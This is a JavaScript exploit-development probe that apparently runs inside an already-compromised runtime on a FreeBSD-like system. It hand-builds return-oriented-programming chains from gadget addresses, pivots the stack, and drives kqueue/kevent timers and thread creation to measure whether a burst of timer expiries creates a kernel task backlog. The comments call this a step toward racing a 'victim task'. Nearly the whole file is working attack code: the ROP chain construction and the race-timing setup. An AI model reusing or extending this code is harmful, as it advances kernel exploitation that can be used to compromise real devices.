// probe143 — compressed-deadline burst: does it build a task backlog? (safe)
//
// probe142 showed the worker keeps up with the natural 2.7 us deadline
// spacing (victim task completed 4 us after the wake, queue empty).  To
// outrun the worker the expiry deadlines must be bunched, so that the timer
// thread enqueues many tasks per microsecond instead of one per attach.
//
// Every decoy gets its own ts:
//     ts_i = C - slope*i        (microseconds, C=3000, slope=3.46)
// because attach_i = attach_0 + i*3.46 us (2.7 us fixed + O(i) wheel walk),
// so deadline_i = attach_i + ts_i = attach_0 + C  (within the model error).
//
// Then a single sentinel -15 on a *separate* kqueue is armed right after the
// decoy arm at +1.8 ms (deadline shortly after the compressed burst), before
// the ticklers are spawned.  A blocking GET on the sentinel measures when its
// task actually runs:
//
//   tvA before decoy arm, tvB after, tvD after sentinel, tvC after 8 threads
//   -> blocking GET(Kt, 1, 100 ms) -> tvE
//
// tvE - tvD ~ 1.75 ms              -> no backlog (sentinel ran at its deadline)
// tvE - tvD >> 1.75 ms (ms scale)  -> compressed burst built a backlog
//
// No delete, no free, no reclaim.
const P143_NDEC = 768;
const P143_NTICK = 8;
const P143_C_US = 3000;
const P143_SLOPE_NS = 2390; // 2.39 us per knote (measured in probe143 run 1)
const P143_SENT_US = 1800;
const P143_DEC_ID0 = 0x1000;
const P143_SENT_ID = 0x5000;

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const backing = native_context.stage.backing;
  const MOV_EDI = native_context.module + 0x25b5a51;

  const KEVENT = S(0x1b4b0);
  const KQUEUE = S(0x1d2d0);
  const GETTIMEOFDAY = S(0x1d930);
  const THR_NEW = S(0x1d470);

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const US = 1n << 64n;
  const frac_ns = (ns) => (BigInt(ns) * US) / 1000000000n;

  const tsSent = m(16);
  write64(tsSent + 0, 0);
  write64(tsSent + 8, frac_ns(P143_SENT_US * 1000));
  const tsBlock = m(16);
  write64(tsBlock + 0, 0);
  write64(tsBlock + 8, 100000000n); // 100 ms

  const chAt = (cbase, i, ident, filter, flags, fflags, data, udata) => {
    const p = cbase + i * 0x20;
    write64(p + 0, ident);
    write16(p + 8, filter);
    write16(p + 10, flags);
    write32(p + 12, fflags);
    write64(p + 16, data);
    write64(p + 24, udata);
  };

  // per-entry compensated timespecs: ts_i = C - slope*i (ns -> 64.64)
  const decCh = m(P143_NDEC * 0x20);
  for (let i = 0; i < P143_NDEC; i++) {
    const ts = m(16);
    const ns = P143_C_US * 1000 - P143_SLOPE_NS * i;
    write64(ts + 0, 0);
    write64(ts + 8, frac_ns(ns));
    chAt(decCh, i, P143_DEC_ID0 + i, -15, 0x1 | 0x10, 0, ts, 0);
  }

  const sentCh = m(0x20);
  chAt(sentCh, 0, P143_SENT_ID, -15, 0x1 | 0x10, 0, tsSent, 0);

  const tvA = m(16);
  const tvB = m(16);
  const tvC = m(16);
  const tvD = m(16);
  const tvE = m(16);
  const ev = m(0x20);

  const threads = [];
  for (let k = 0; k < P143_NTICK; k++) {
    const st = m(0x800);
    const tl = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const tev = m(0x20);
    const H = st + 0x400;
    const BODY = H + 16;
    let ci = 0;
    const e = (x) => {
      write64(H + ci * 8, x);
      ci++;
    };
    e(t.pop_rax);
    e(t.ret);
    e(t.pop_rdi);
    e(0);
    e(MOV_EDI);
    e(t.pop_rsi);
    e(0);
    e(t.pop_rdx);
    e(0);
    e(t.pop_rcx);
    e(tev);
    e(t.pop_r8);
    e(1);
    e(t.pop_r9);
    e(0);
    e(KEVENT);
    e(t.pop_rsp);
    e(BODY);
    const param = m(0x68);
    write64(param + 0x00, t.pop_rax);
    write64(param + 0x10, st);
    write64(param + 0x18, 0x400);
    write64(param + 0x20, tl);
    write64(param + 0x30, ct);
    write64(param + 0x38, pt);
    threads.push({ st, H, param });
  }
  const patchKdSlots = (addr) => {
    for (const th of threads) write64(th.H + 16 + 8, addr);
  };

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  const kdSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kqd' });
  const ktSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kqt' });

  calls.push({ raw: [t.pop_rdi, tvA, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvA' });
  calls.push({ raw: [t.pop_rdi, kdSlot, MOV_EDI], tag: 'rdKd' });
  calls.push({ raw: [t.pop_r8, 0, t.pop_r9, 0], tag: 'zero89' });

  const decSlot = nextSlot();
  calls.push({
    raw: [t.pop_rsi, decCh, t.pop_rdx, P143_NDEC, t.pop_rcx, 0, KEVENT, t.pop_rdi, decSlot, t.store_rax],
    tag: 'dec',
  });
  calls.push({ raw: [t.pop_rdi, tvB, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvB' });

  calls.push({ raw: [t.pop_rdi, ktSlot, MOV_EDI], tag: 'rdKt' });
  const sentSlot = nextSlot();
  calls.push({
    raw: [t.pop_rsi, sentCh, t.pop_rdx, 1, t.pop_rcx, 0, KEVENT, t.pop_rdi, sentSlot, t.store_rax],
    tag: 'sent',
  });
  calls.push({ raw: [t.pop_rdi, tvD, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvD' });

  for (let k = 0; k < P143_NTICK; k++)
    calls.push({ address: THR_NEW, args: [threads[k].param, 0x68], tag: 'thr' + k });
  calls.push({ raw: [t.pop_rdi, tvC, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvC' });

  calls.push({ raw: [t.pop_rdi, ktSlot, MOV_EDI], tag: 'rdKt2' });
  const gSlot = nextSlot();
  calls.push({
    raw: [
      t.pop_rsi, 0,
      t.pop_rdx, 0,
      t.pop_rcx, ev,
      t.pop_r8, 1,
      t.pop_r9, tsBlock,
      KEVENT,
      t.pop_rdi, gSlot, t.store_rax,
    ],
    tag: 'g',
  });
  calls.push({ raw: [t.pop_rdi, tvE, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvE' });

  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  patchKdSlots(kdSlot);

  globalThis.PROBE_OUTPUTS = [
    { tag: 'tvA', addr: tvA, length: 16 },
    { tag: 'tvB', addr: tvB, length: 16 },
    { tag: 'tvC', addr: tvC, length: 16 },
    { tag: 'tvD', addr: tvD, length: 16 },
    { tag: 'tvE', addr: tvE, length: 16 },
    { tag: 'ev', addr: ev, length: 32 },
  ];
  return calls;
}
